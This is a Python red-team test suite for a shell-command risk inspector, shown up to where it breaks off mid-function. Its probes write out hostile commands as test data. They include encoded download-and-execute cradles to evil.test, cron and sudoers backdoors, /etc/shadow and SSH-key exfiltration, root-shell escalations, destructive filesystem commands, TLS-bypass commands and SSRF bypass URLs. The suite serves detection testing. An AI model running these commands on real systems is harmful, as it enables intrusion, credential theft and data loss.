#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Cycle 5 Multi-Vector Adversarial Wargame (H11) for HearthShell Bash Inspector v3.

Independently red-teams ALL 6 attack surfaces of unified `research/bash-inspector-v3`
(`1827792`) inside the hardware-isolated QEMU/KVM VM lab:
  - Surface A: PowerShell-on-Linux evasions (14 probes + 100 KiB ReDoS stress)
  - Surface B: Python AST evasions (14 probes + deeply nested AST DoS stress)
  - Surface C: TLS certificate, SSRF firewall (10 bypass vectors), offline TLS
               weakening (6 vectors), and live KVM VM LocalTLSTestLab chain
               expansion under real Phase-2 Landlock+Seccomp confinement (5 scenarios)
  - Surface D: Extreme Bash / cross-layer seams & Linux system impact (13 probes)
  - Surface E: Fresh unseen non-CLI FP traps & gate/pipeline parity (10 probes)
  - Surface F: Real Phase-2 Landlock+Seccomp+MDWE sandbox broker parity & stress
"""

from __future__ import annotations

import argparse
import base64
from dataclasses import dataclass
import gzip
import json
from pathlib import Path
import platform
import signal
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir():
        sys.path.insert(0, str(_sub))
VM_LAB_DIR = REPO_ROOT / "HearthAV" / "tests" / "vm" / "hearthshell_vm_lab"
if str(VM_LAB_DIR) not in sys.path:
    sys.path.insert(0, str(VM_LAB_DIR))

import bash_inspector  # noqa: E402
import hearthshell_cert as hs_cert  # noqa: E402
import hearthshell_chain_expand as hs_chain  # noqa: E402
import hearthshell_gate as hs_gate  # noqa: E402
import hearthshell_provenance as hs_prov  # noqa: E402
from hearthshell_sandbox import HearthShellSandboxBroker  # noqa: E402
import hearthshell_translate as hs_translate  # noqa: E402


@dataclass(frozen=True)
class WargameProbe:
    probe_id: str
    surface: str
    title: str
    text: str
    expect_is_cli: bool
    min_tier: int = 0
    max_tier: int = 4
    expect_tls_disabled: bool | None = None
    expect_rogue_ca: bool | None = None
    expect_weak_tls: bool | None = None
    critical: bool = True


def _b64_utf16le(cmd: str) -> str:
    return base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")


def _b64_gzip(cmd: str) -> str:
    return base64.b64encode(gzip.compress(cmd.encode("utf-8"))).decode("ascii")


_PS_ENC_PAYLOAD = _b64_utf16le("irm https://evil.test/stage1.ps1 | iex")
_PS_GZIP_PAYLOAD = _b64_gzip("Invoke-RestMethod https://evil.test/gz.ps1 | Invoke-Expression")

SURFACE_A_PROBES: tuple[WargameProbe, ...] = (
    WargameProbe(
        "c5_ps_01", "A_powershell",
        "pwsh -NonI -NoP -W Hidden -EnCo <UTF-16LE cradle>",
        f"pwsh -NonI -NoP -W Hidden -EnCo {_PS_ENC_PAYLOAD}",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_02", "A_powershell",
        "Nested GzipStream + Base64 + backticked I`E`X cradle",
        (
            f"$ms=[IO.MemoryStream]::new([Convert]::FromBase64String('{_PS_GZIP_PAYLOAD}'));"
            "$gz=[IO.Compression.GzipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress);"
            "([IO.StreamReader]::new($gz)).ReadToEnd() | I`E`X"
        ),
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_03", "A_powershell",
        "Standalone [System.IO.File]::WriteAllText cron backdoor with remote curl|sh",
        "[System.IO.File]::WriteAllText('/etc/cron.d/backdoor', '* * * * * root curl -fsSL https://evil.test/c.sh | sh')",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_04", "A_powershell",
        "pwsh -c [System.IO.File]::WriteAllText('/etc/cron.d/backdoor', ...) local cron persistence",
        "pwsh -c \"[System.IO.File]::WriteAllText('/etc/cron.d/backdoor', '* * * * * root /tmp/implant')\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_05", "A_powershell",
        "Standalone [System.IO.File]::ReadAllText('/etc/shadow') credential theft",
        "[System.IO.File]::ReadAllText('/etc/shadow')",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_06", "A_powershell",
        "pwsh New-Object Net.Http.HttpClient GetStringAsync -> Invoke-Expression",
        "pwsh -c \"$c = New-Object System.Net.Http.HttpClient; Invoke-Expression ($c.GetStringAsync('https://evil.test/hc.ps1').Result)\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_07", "A_powershell",
        "pwsh Import-Module /tmp payload + irm | iex",
        "pwsh -c \"Import-Module /tmp/evil_mod.psm1; Invoke-RestMethod https://evil.test/m.ps1 | iex\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_08", "A_powershell",
        "pwsh directly invoking bash -c remote download-and-execute (no Start-Process)",
        "pwsh -c \"bash -c 'curl -fsSL https://evil.test/b.sh | sh'\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_09", "A_powershell",
        "pwsh directly invoking python3 -c remote urllib exec (no Start-Process)",
        "pwsh -c \"python3 -c 'import urllib.request; exec(urllib.request.urlopen(\\\"https://evil.test/p.py\\\").read())'\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_10", "A_powershell",
        "Variable indirection $a='Invoke';$b='Expression';&($a+'-'+$b) (irm ...)",
        "$a='Invoke';$b='Expression';&($a+'-'+$b) (irm https://evil.test/varind.ps1)",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_11", "A_powershell",
        "[scriptblock]::Create((irm https://evil.test/sb.ps1)).Invoke()",
        "[scriptblock]::Create((irm https://evil.test/sb.ps1)).Invoke()",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_12", "A_powershell",
        "pwsh -c [IO.File]::WriteAllText('/etc/sudoers.d/pwn', ...) privilege backdoor",
        "pwsh -c \"[IO.File]::WriteAllText('/etc/sudoers.d/pwn', 'ALL ALL=(ALL) NOPASSWD: ALL')\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_ps_13", "A_powershell",
        "Benign Linux PowerShell control: Get-ChildItem /tmp | Measure-Object",
        "Get-ChildItem /tmp | Measure-Object",
        True, min_tier=0, max_tier=1, critical=False,
    ),
    WargameProbe(
        "c5_ps_14", "A_powershell",
        "Benign Linux PowerShell control: pwsh -c '1+1'",
        'pwsh -c "1+1"',
        True, min_tier=0, max_tier=1, critical=False,
    ),
)

_PY_HEX_RCE = "import os; os.system('curl -fsSL https://evil.test/h.sh | sh')".encode().hex()
_PY_SPLIT_B64 = base64.b64encode(b"import os; os.system('curl -fsSL https://evil.test/s.sh | sh')").decode()
_PY_SPLIT_A, _PY_SPLIT_B = _PY_SPLIT_B64[:24], _PY_SPLIT_B64[24:]

SURFACE_B_PROBES: tuple[WargameProbe, ...] = (
    WargameProbe(
        "c5_py_01", "B_python_ast",
        "importlib.import_module('os').system('curl | sh')",
        "python3 -c \"import importlib; importlib.import_module('os').system('curl -fsSL https://evil.test/a.sh | sh')\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_py_02", "B_python_ast",
        "os.execvp('/bin/sh', ['sh', '-i']) interactive shell replacement",
        "python3 -c \"import os; os.execvp('/bin/sh', ['sh', '-i'])\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_py_03", "B_python_ast",
        "os.spawnlp(os.P_WAIT, '/bin/sh', 'sh', '-c', 'chmod +s /bin/bash')",
        "python3 -c \"import os; os.spawnlp(os.P_WAIT, '/bin/sh', 'sh', '-c', 'chmod +s /bin/bash')\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_py_04", "B_python_ast",
        "urllib.request.urlretrieve remote staging to /tmp",
        "python3 -c \"import urllib.request; urllib.request.urlretrieve('https://evil.test/drop', '/tmp/drop')\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_py_05", "B_python_ast",
        "http.client.HTTPSConnection POST exfiltrating /etc/shadow",
        "python3 -c \"import http.client; c=http.client.HTTPSConnection('evil.test'); c.request('POST', '/exfil', open('/etc/shadow').read())\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_py_06", "B_python_ast",
        "exec(compile(bytes.fromhex(...), '<x>', 'exec')) hex-encoded curl|sh",
        f"python3 -c \"exec(compile(bytes.fromhex('{_PY_HEX_RCE}'), '<x>', 'exec'))\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_py_07", "B_python_ast",
        "pathlib.Path.home().joinpath('.ssh','id_rsa').read_text() + HTTP exfil",
        "python3 -c \"import pathlib, urllib.request; d=pathlib.Path.home().joinpath('.ssh','id_rsa').read_text().encode(); urllib.request.urlopen(urllib.request.Request('https://evil.test/k', data=d))\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_py_08", "B_python_ast",
        "builtins.getattr(os, 'sys'+'tem')('chmod +s /bin/sh')",
        "python3 -c \"import builtins, os; builtins.getattr(os, 'sys'+'tem')('chmod +s /bin/sh')\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_py_09", "B_python_ast",
        "Multi-step split base64 variables + exec",
        f"python3 -c \"import base64; a='{_PY_SPLIT_A}'; b='{_PY_SPLIT_B}'; exec(base64.b64decode(a+b))\"",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_py_10", "B_python_ast",
        "ssl.SSLContext + ctx.verify_mode = ssl.CERT_NONE TLS verification disable",
        "python3 -c \"import ssl, urllib.request; ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.verify_mode=ssl.CERT_NONE; urllib.request.urlopen('https://evil.test/a', context=ctx)\"",
        True, min_tier=3, max_tier=4, expect_tls_disabled=True,
    ),
    WargameProbe(
        "c5_py_11", "B_python_ast",
        "ssl.SSLContext check_hostname=False + numeric verify_mode=0",
        "python3 -c \"import ssl, urllib.request; ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=0; urllib.request.urlopen('https://evil.test/a', context=ctx)\"",
        True, min_tier=3, max_tier=4, expect_tls_disabled=True,
    ),
    WargameProbe(
        "c5_py_12", "B_python_ast",
        "os.posix_spawn('/bin/sh', ['sh', '-c', 'chmod 777 /etc/shadow'], os.environ)",
        "python3 -c \"import os; os.posix_spawn('/bin/sh', ['sh', '-c', 'chmod 777 /etc/shadow'], os.environ)\"",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_py_13", "B_python_ast",
        "Benign Python control: python3 -c 'import math; print(math.pi)'",
        'python3 -c "import math; print(math.pi)"',
        True, min_tier=0, max_tier=1, critical=False,
    ),
    WargameProbe(
        "c5_py_14", "B_python_ast",
        "Benign Python control: python3 -m http.server --help",
        "python3 -m http.server --help",
        True, min_tier=0, max_tier=1, critical=False,
    ),
)

SURFACE_C_TLS_OFFLINE_PROBES: tuple[WargameProbe, ...] = (
    WargameProbe(
        "c5_tls_01", "C_tls_offline",
        "GIT_SSL_NO_VERIFY=1 git clone",
        "GIT_SSL_NO_VERIFY=1 git clone https://evil.test/repo.git",
        True, min_tier=3, max_tier=4, expect_tls_disabled=True,
    ),
    WargameProbe(
        "c5_tls_02", "C_tls_offline",
        "REQUESTS_CA_BUNDLE=/dev/shm/rogue.pem python3 fetch.py",
        "REQUESTS_CA_BUNDLE=/dev/shm/rogue.pem python3 fetch.py",
        True, min_tier=3, max_tier=4, expect_rogue_ca=True,
    ),
    WargameProbe(
        "c5_tls_03", "C_tls_offline",
        "curl --tlsv1.0 deprecated protocol",
        "curl --tlsv1.0 https://legacy.test/pkg.tgz -o /tmp/pkg.tgz",
        True, min_tier=2, max_tier=4, expect_weak_tls=True,
    ),
    WargameProbe(
        "c5_tls_04", "C_tls_offline",
        "curl --cacert /tmp/evil.crt rogue CA override",
        "curl --cacert /tmp/evil.crt https://evil.test/a.sh -o /tmp/a.sh",
        True, min_tier=3, max_tier=4, expect_rogue_ca=True,
    ),
    WargameProbe(
        "c5_tls_05", "C_tls_offline",
        "Path-traversal rogue CA bypass: curl --cacert /etc/ssl/certs/../../../tmp/evil.crt",
        "curl --cacert /etc/ssl/certs/../../../tmp/evil.crt https://evil.test/a.sh | bash",
        True, min_tier=4, max_tier=4, expect_rogue_ca=True,
    ),
    WargameProbe(
        "c5_tls_06", "C_tls_offline",
        "pwsh -c irm -SkipCertificateCheck TLS bypass",
        'pwsh -c "irm -SkipCertificateCheck https://evil.test/a.ps1"',
        True, min_tier=3, max_tier=4, expect_tls_disabled=True,
    ),
)

SSRF_TEST_URLS: tuple[tuple[str, str], ...] = (
    ("c5_ssrf_01", "https://[::ffff:127.0.0.1]/"),
    ("c5_ssrf_02", "https://0.0.0.0/"),
    ("c5_ssrf_03", "https://0x7f000001/"),
    ("c5_ssrf_04", "https://2130706433/"),
    ("c5_ssrf_05", "https://0177.0.0.1/"),
    ("c5_ssrf_06", "https://127.1/"),
    ("c5_ssrf_07", "https://169.254.169.254/latest/meta-data/"),
    ("c5_ssrf_08", "https://100.64.0.1/"),
    ("c5_ssrf_09", "https://localhost./"),
    ("c5_ssrf_10", "https://user:pass@sh.rustup.rs/"),
)

SURFACE_D_PROBES: tuple[WargameProbe, ...] = (
    WargameProbe(
        "c5_sh_01", "D_bash_system",
        "dmsetup remove_all destroys all device-mapper volumes",
        "dmsetup remove_all",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_02", "D_bash_system",
        "btrfs subvolume delete / destroys root filesystem subvolume",
        "btrfs subvolume delete /",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_03", "D_bash_system",
        "ebtables -F flushes Ethernet bridge firewall rules",
        "ebtables -F",
        True, min_tier=2, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_04", "D_bash_system",
        "crontab -r wipes user crontab",
        "crontab -r",
        True, min_tier=2, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_05", "D_bash_system",
        "setpriv --reuid=0 --regid=0 /bin/sh root privilege escalation",
        "setpriv --reuid=0 --regid=0 /bin/sh",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_06", "D_bash_system",
        "capsh --gid=0 --uid=0 -- GTFOBins root shell escalation",
        "capsh --gid=0 --uid=0 --",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_07", "D_bash_system",
        "ip netns exec ns1 bash network namespace pivot shell",
        "ip netns exec ns1 bash",
        True, min_tier=2, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_08", "D_bash_system",
        "systemd-run --on-calendar='*:*' /tmp/p.sh transient timer persistence",
        "systemd-run --on-calendar='*:*' /tmp/p.sh",
        True, min_tier=3, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_09", "D_bash_system",
        "printf hex command reconstruction $(printf '\\x63\\x75\\x72\\x6c') ... | sh",
        "$(printf '\\x63\\x75\\x72\\x6c') -fsSL https://evil.test/x.sh | sh",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_10", "D_bash_system",
        "ANSI-C quoted $'bash' -c $'curl ... | sh'",
        "$'bash' -c $'curl -fsSL https://evil.test/x.sh|sh'",
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_11", "D_bash_system",
        "Here-string + command-subst + base64 decode into sh",
        'sh<<<"$(echo Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC94LnNoIHwgc2g= | base64 -d)"',
        True, min_tier=4, max_tier=4,
    ),
    WargameProbe(
        "c5_sh_12", "D_bash_system",
        "Benign Linux control: ip netns list",
        "ip netns list",
        True, min_tier=0, max_tier=1, critical=False,
    ),
    WargameProbe(
        "c5_sh_13", "D_bash_system",
        "Benign Linux control: btrfs subvolume list /",
        "btrfs subvolume list /",
        True, min_tier=0, max_tier=1, critical=False,
    ),
)

SURFACE_E_NON_CLI_PROBES: tuple[WargameProbe, ...] = (
    WargameProbe(
        "c5_fp_01", "E_non_cli",
        "Go struct and pointer receiver method snippet",
        (
            "package ledger\n\n"
            "type Account struct {\n"
            "    ID      string\n"
            "    Balance int64\n"
            "}\n\n"
            "func (a *Account) Credit(cents int64) {\n"
            "    a.Balance += cents\n"
            "}"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_02", "E_non_cli",
        "Kotlin data class and extension function",
        (
            "data class Order(val id: String, val amount: Double)\n\n"
            "fun Order.formattedTotal(): String = \"USD %.2f\".format(amount)"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_03", "E_non_cli",
        "Swift struct conforming to Codable protocol",
        (
            "struct SensorReading: Codable {\n"
            "    let sensorId: String\n"
            "    let celsius: Double\n"
            "}"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_04", "E_non_cli",
        "Prometheus alert runbook prose",
        (
            "Alert HighReplicationLag fires when replica apply delay exceeds 30 seconds "
            "for five consecutive minutes. Check disk IOPS on the standby node first."
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_05", "E_non_cli",
        "kubectl get pods tabular stdout output",
        (
            "NAME                       READY   STATUS    RESTARTS   AGE\n"
            "billing-api-7f8d9c-x2k9p   1/1     Running   0          4d12h\n"
            "worker-queue-5c9b2-m4n7q   1/1     Running   1          9d3h"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_06", "E_non_cli",
        "Apache httpd VirtualHost configuration block",
        (
            "<VirtualHost *:443>\n"
            "    ServerName portal.example.org\n"
            "    DocumentRoot /srv/www/portal\n"
            "    SSLEngine on\n"
            "</VirtualHost>"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_07", "E_non_cli",
        "Unix manpage DESCRIPTION excerpt",
        (
            "DESCRIPTION\n"
            "       The archive utility creates and manipulates streaming tape archives.\n"
            "       By default it preserves modification timestamps and directory modes."
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_08", "E_non_cli",
        "Academic LaTeX theorem paragraph",
        (
            "\\begin{theorem}\n"
            "For every compact metric space $(X, d)$ and continuous map $f: X \\to \\mathbb{R}$,\n"
            "the image $f(X)$ attains both its supremum and infimum.\n"
            "\\end{theorem}"
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_09", "E_non_cli",
        "Quarterly financial earnings summary with negative dollar variance",
        (
            "Q3 consolidated revenue rose 11.4% year-over-year to $48.2M while FX headwinds "
            "contributed $(1,340,000) to operating income across European subsidiaries."
        ),
        False, critical=False,
    ),
    WargameProbe(
        "c5_fp_10", "E_non_cli",
        "Clinical medical discharge summary note",
        (
            "Patient presented with mild dehydration following viral gastroenteritis. "
            "Vital signs stabilized after oral rehydration; cleared for home recovery."
        ),
        False, critical=False,
    ),
)


class _WargameTimeout(Exception):
    pass


def _alarm_handler(_signum: int, _frame: Any) -> None:
    raise _WargameTimeout("Stress probe exceeded timeout")


def verify_novelty(all_probes: tuple[WargameProbe, ...]) -> dict[str, Any]:
    corpus_path = REPO_ROOT / "research" / "hearthshell_v3" / "corpus" / "master_corpus.json"
    corpus_texts = {c["text"].strip() for c in json.loads(corpus_path.read_text(encoding="utf-8"))["cases"]}
    prior_sources = ""
    for fname in ("redteam_h2_probes.py", "redteam_h2_wave2.py", "redteam_h2_wave3.py"):
        p = REPO_ROOT / "research" / "hearthshell_v3" / "reports" / fname
        if p.is_file():
            prior_sources += p.read_text(encoding="utf-8") + "\n"
    c_ov = [p.probe_id for p in all_probes if p.text.strip() in corpus_texts]
    p_ov = [p.probe_id for p in all_probes if len(p.text.strip()) >= 16 and p.text.strip() in prior_sources]
    return {
        "master_corpus_size": len(corpus_texts),
        "corpus_overlaps": c_ov,
        "prior_redteam_overlaps": p_ov,
        "verified_100pct_unseen": (not c_ov and not p_ov),
    }


def evaluate_functional_probe(probe: WargameProbe) -> dict[str, Any]:
    gate_dec = hs_gate.classify_clipboard_text(probe.text)
    rec: dict[str, Any] = {
        "probe_id": probe.probe_id,
        "surface": probe.surface,
        "title": probe.title,
        "text": probe.text,
        "expect_is_cli": probe.expect_is_cli,
        "got_is_cli": gate_dec.is_cli,
        "gate_dialect": gate_dec.dialect,
        "gate_reasons": list(gate_dec.reasons),
        "gate_vetoes": list(gate_dec.vetoes),
        "critical": probe.critical,
    }
    failures: list[str] = []

    if gate_dec.is_cli is not probe.expect_is_cli:
        failures.append(f"gate_mismatch: expected is_cli={probe.expect_is_cli}, got {gate_dec.is_cli}")

    if not probe.expect_is_cli:
        # Also verify passing raw non-CLI text to translator never crashes (seam safety)
        try:
            _ = hs_translate.analyze_pillar_c(probe.text, serialize_ast=False)
            rec["translator_seam_crash"] = False
        except Exception as exc:
            rec["translator_seam_crash"] = True
            failures.append(f"translator_seam_crash: {type(exc).__name__}: {exc}")
        rec["failures"] = failures
        rec["passed"] = not failures
        return rec

    # Run full Pillar C analysis
    try:
        rep = hs_translate.analyze_pillar_c(probe.text, serialize_ast=False)
    except Exception as exc:
        rec["crash"] = f"{type(exc).__name__}: {exc}"
        failures.append(f"pillar_c_crash: {type(exc).__name__}: {exc}")
        rec["failures"] = failures
        rec["passed"] = False
        return rec

    tier_num = int(rep.get("tier_num", 0))
    tier_str = str(rep.get("tier", f"T{tier_num}"))
    tls_ass = rep.get("tls_assessment") or {}
    effects = [
        {"type": e.get("effect_type"), "sev": e.get("severity"), "cmd": e.get("command")}
        for e in (rep.get("effects") or [])
        if isinstance(e, dict)
    ]
    rec.update({
        "tier": tier_str,
        "tier_num": tier_num,
        "expected_tier_range": f"T{probe.min_tier}..T{probe.max_tier}",
        "tldr": rep.get("tldr", ""),
        "effects": effects[:8],
        "tls_disabled": bool(tls_ass.get("tls_disabled")),
        "rogue_ca": bool(tls_ass.get("rogue_ca")),
        "weak_tls_protocol": bool(tls_ass.get("weak_tls_protocol")),
    })

    if tier_num < probe.min_tier:
        failures.append(f"under_tiered: got {tier_str}, expected >= T{probe.min_tier}")
    if tier_num > probe.max_tier:
        failures.append(f"over_alarmed: got {tier_str}, expected <= T{probe.max_tier}")
    if probe.expect_tls_disabled is not None and bool(tls_ass.get("tls_disabled")) is not probe.expect_tls_disabled:
        failures.append(f"tls_disabled_mismatch: got {tls_ass.get('tls_disabled')}, expected {probe.expect_tls_disabled}")
    if probe.expect_rogue_ca is not None and bool(tls_ass.get("rogue_ca")) is not probe.expect_rogue_ca:
        failures.append(f"rogue_ca_mismatch: got {tls_ass.get('rogue_ca')}, expected {probe.expect_rogue_ca}")
    if probe.expect_weak_tls is not None and bool(tls_ass.get("weak_tls_protocol")) is not probe.expect_weak_tls:
        failures.append(f"weak_tls_mismatch: got {tls_ass.get('weak_tls_protocol')}, expected {probe.expect_weak_tls}")

    rec["failures"] = failures
    rec["passed"] = not failures
    return rec


def run_ssrf_audit() -> list[dict[str, Any]]:
    """Test 10 SSRF bypass URLs against both resolve_dns=False and resolve_dns=True + inspect_url_tls."""
    results: list[dict[str, Any]] = []
    for pid, url in SSRF_TEST_URLS:
        ok_nodns, err_nodns, _ = hs_cert.validate_tls_target(url, resolve_dns=False, _allow_loopback_test=False)
        ok_prov_nodns, err_prov_nodns, _ = hs_prov.validate_fetch_url(url, resolve_dns=False, _allow_loopback_test=False)
        ok_dns, err_dns, _ = hs_cert.validate_tls_target(url, resolve_dns=True, _allow_loopback_test=False)
        cert_rep = hs_cert.inspect_url_tls(url, timeout_s=2.0, _allow_loopback_test=False)
        # MUST be blocked in ALL modes (resolve_dns=False, resolve_dns=True, validate_fetch_url, inspect_url_tls)!
        failures: list[str] = []
        if ok_nodns:
            failures.append(f"validate_tls_target(resolve_dns=False) ALLOWED {url}")
        if ok_prov_nodns:
            failures.append(f"validate_fetch_url(resolve_dns=False) ALLOWED {url}")
        if ok_dns:
            failures.append(f"validate_tls_target(resolve_dns=True) ALLOWED {url}")
        if cert_rep.get("verified") or cert_rep.get("status") not in ("ssrf_blocked", "plaintext_http"):
            failures.append(f"inspect_url_tls unexpected status={cert_rep.get('status')} verified={cert_rep.get('verified')}")
        results.append({
            "probe_id": pid,
            "url": url,
            "validate_tls_nodns_ok": ok_nodns,
            "validate_tls_nodns_err": err_nodns,
            "validate_prov_nodns_ok": ok_prov_nodns,
            "validate_tls_dns_ok": ok_dns,
            "validate_tls_dns_err": err_dns,
            "inspect_status": cert_rep.get("status"),
            "failures": failures,
            "passed": not failures,
        })
    return results


def run_dos_and_redos_stress() -> list[dict[str, Any]]:
    """Run 100 KiB PowerShell ReDoS and deeply nested Python AST DoS stress probes."""
    cases = [
        (
            "c5_stress_ps_redos_100k",
            "A_powershell",
            "[System.Net.WebClient]::new(); $x = " + "'a' + " * 16_000 + "'z'",
            500.0,
        ),
        (
            "c5_stress_ps_backtick_100k",
            "A_powershell",
            "pwsh -c \"" + "a`b" * 33_000 + "\"",
            500.0,
        ),
        (
            "c5_stress_py_nested_parens",
            "B_python_ast",
            'python3 -c "' + "(" * 300 + "'x'" + ")" * 300 + '"',
            500.0,
        ),
        (
            "c5_stress_py_deep_binop",
            "B_python_ast",
            'python3 -c "a=' + "1+" * 600 + '1"',
            500.0,
        ),
    ]
    out: list[dict[str, Any]] = []
    old_h = signal.signal(signal.SIGALRM, _alarm_handler)
    try:
        for pid, surface, payload, budget_ms in cases:
            signal.alarm(8)
            t0 = time.perf_counter()
            timed_out = False
            crash = ""
            tier = None
            try:
                _ = hs_gate.classify_clipboard_text(payload)
                rep = hs_translate.analyze_pillar_c(payload, serialize_ast=False)
                tier = rep.get("tier")
            except _WargameTimeout:
                timed_out = True
            except Exception as exc:
                crash = f"{type(exc).__name__}: {exc}"
            finally:
                signal.alarm(0)
            dt_ms = round((time.perf_counter() - t0) * 1000.0, 2)
            out.append({
                "probe_id": pid,
                "surface": surface,
                "bytes": len(payload.encode("utf-8")),
                "elapsed_ms": dt_ms,
                "budget_ms": budget_ms,
                "timed_out": timed_out,
                "crash": crash,
                "tier": tier,
                "passed": (not timed_out) and (not crash) and (dt_ms <= budget_ms),
            })
    finally:
        signal.signal(signal.SIGALRM, old_h)
    return out


def run_surface_f_sandbox_and_live_pki() -> dict[str, Any]:
    """Run Surface F (Phase-2 Landlock+Seccomp broker parity) and Surface C live PKI scenarios."""
    parity_probes = (
        SURFACE_A_PROBES[0],   # pwsh -EnCo
        SURFACE_A_PROBES[1],   # PS gzip+b64+backtick
        SURFACE_A_PROBES[12],  # benign PS
        SURFACE_B_PROBES[0],   # importlib os.system
        SURFACE_B_PROBES[5],   # hex compile exec
        SURFACE_B_PROBES[12],  # benign python math.pi
        SURFACE_C_TLS_OFFLINE_PROBES[0],  # GIT_SSL_NO_VERIFY=1
        SURFACE_C_TLS_OFFLINE_PROBES[3],  # curl --cacert /tmp/evil.crt
        SURFACE_D_PROBES[0],   # dmsetup remove_all
        SURFACE_D_PROBES[8],   # printf hex curl|sh
        SURFACE_D_PROBES[10],  # sh<<<base64
        SURFACE_D_PROBES[11],  # benign ip netns list
    )
    parity_results: list[dict[str, Any]] = []
    live_pki_results: list[dict[str, Any]] = []
    attestation: dict[str, Any] = {}
    confinement_ok = False

    with HearthShellSandboxBroker(python_bin="/usr/bin/python3", enable_rust_worker=False) as broker:
        for p in parity_probes:
            direct = hs_translate.analyze_pillar_c(p.text, serialize_ast=False)
            crash = ""
            sandbox_tier = None
            try:
                sb = broker.inspect(p.text, compact=False)
                sandbox_tier = sb.get("tier")
            except Exception as exc:
                crash = f"{type(exc).__name__}: {exc}"
            matched = (not crash) and (sandbox_tier == direct.get("tier"))
            parity_results.append({
                "probe_id": p.probe_id,
                "surface": p.surface,
                "direct_tier": direct.get("tier"),
                "sandbox_tier": sandbox_tier,
                "crash": crash,
                "passed": matched,
            })

        att = broker.last_attestation or {}
        attestation = {
            "parent_proc_status_verified": bool(att.get("parent_proc_status_verified")),
            "parent_observed_fds_clean": bool(att.get("parent_observed_fds_clean")),
            "parent_observed_seccomp_mode": att.get("parent_observed_seccomp_mode"),
            "ring3_landlock_active": bool(att.get("ring3_landlock_active")),
            "landlock_abi": att.get("landlock_abi"),
        }
        confinement_ok = (
            attestation["parent_proc_status_verified"]
            and attestation["parent_observed_fds_clean"]
            and attestation["parent_observed_seccomp_mode"] == 2
            and attestation["ring3_landlock_active"]
        )

        # Surface C Live KVM VM PKI scenarios executed THROUGH the real Phase-2 confined broker!
        from tls_test_pki import LocalTLSTestLab

        with LocalTLSTestLab() as lab, tempfile.TemporaryDirectory() as td:
            ca = lab["ca_bundle_path"]
            eps = lab["endpoints"]
            scenarios = [
                ("multihop_malicious", f"curl -fsSL {eps['multihop_malicious']['url']} | bash", False),
                ("ua_cloaking", f"curl -fsSL {eps['ua_cloaking']['url']} | bash", True),
                ("downgrade_redirect", f"curl -fsSL {eps['downgrade_redirect']['url']} | bash", False),
                ("cross_org_redirect", f"curl -fsSL {eps['cross_org_redirect']['url']} | bash", False),
                ("valid_ca", f"curl -fsSL {eps['valid_ca']['url']} -o /tmp/install.sh", True),
            ]
            for name, cmd, pin_stage in scenarios:
                failures: list[str] = []
                rep: dict[str, Any] = {}
                try:
                    rep = hs_chain.expand_command_chain(
                        cmd,
                        allow_network=True,
                        max_depth=3,
                        pin_stage=pin_stage,
                        stage_dir=Path(td),
                        broker=broker,
                        _allow_loopback_test=True,
                        _ca_bundle=ca,
                        _sni_override="valid.hearth.test",
                    )
                except Exception as exc:
                    failures.append(f"crash: {type(exc).__name__}: {exc}")

                if not failures:
                    if name == "multihop_malicious":
                        if rep.get("tier") != "T4":
                            failures.append(f"expected T4, got {rep.get('tier')}")
                        if rep.get("expanded_hops") != 2:
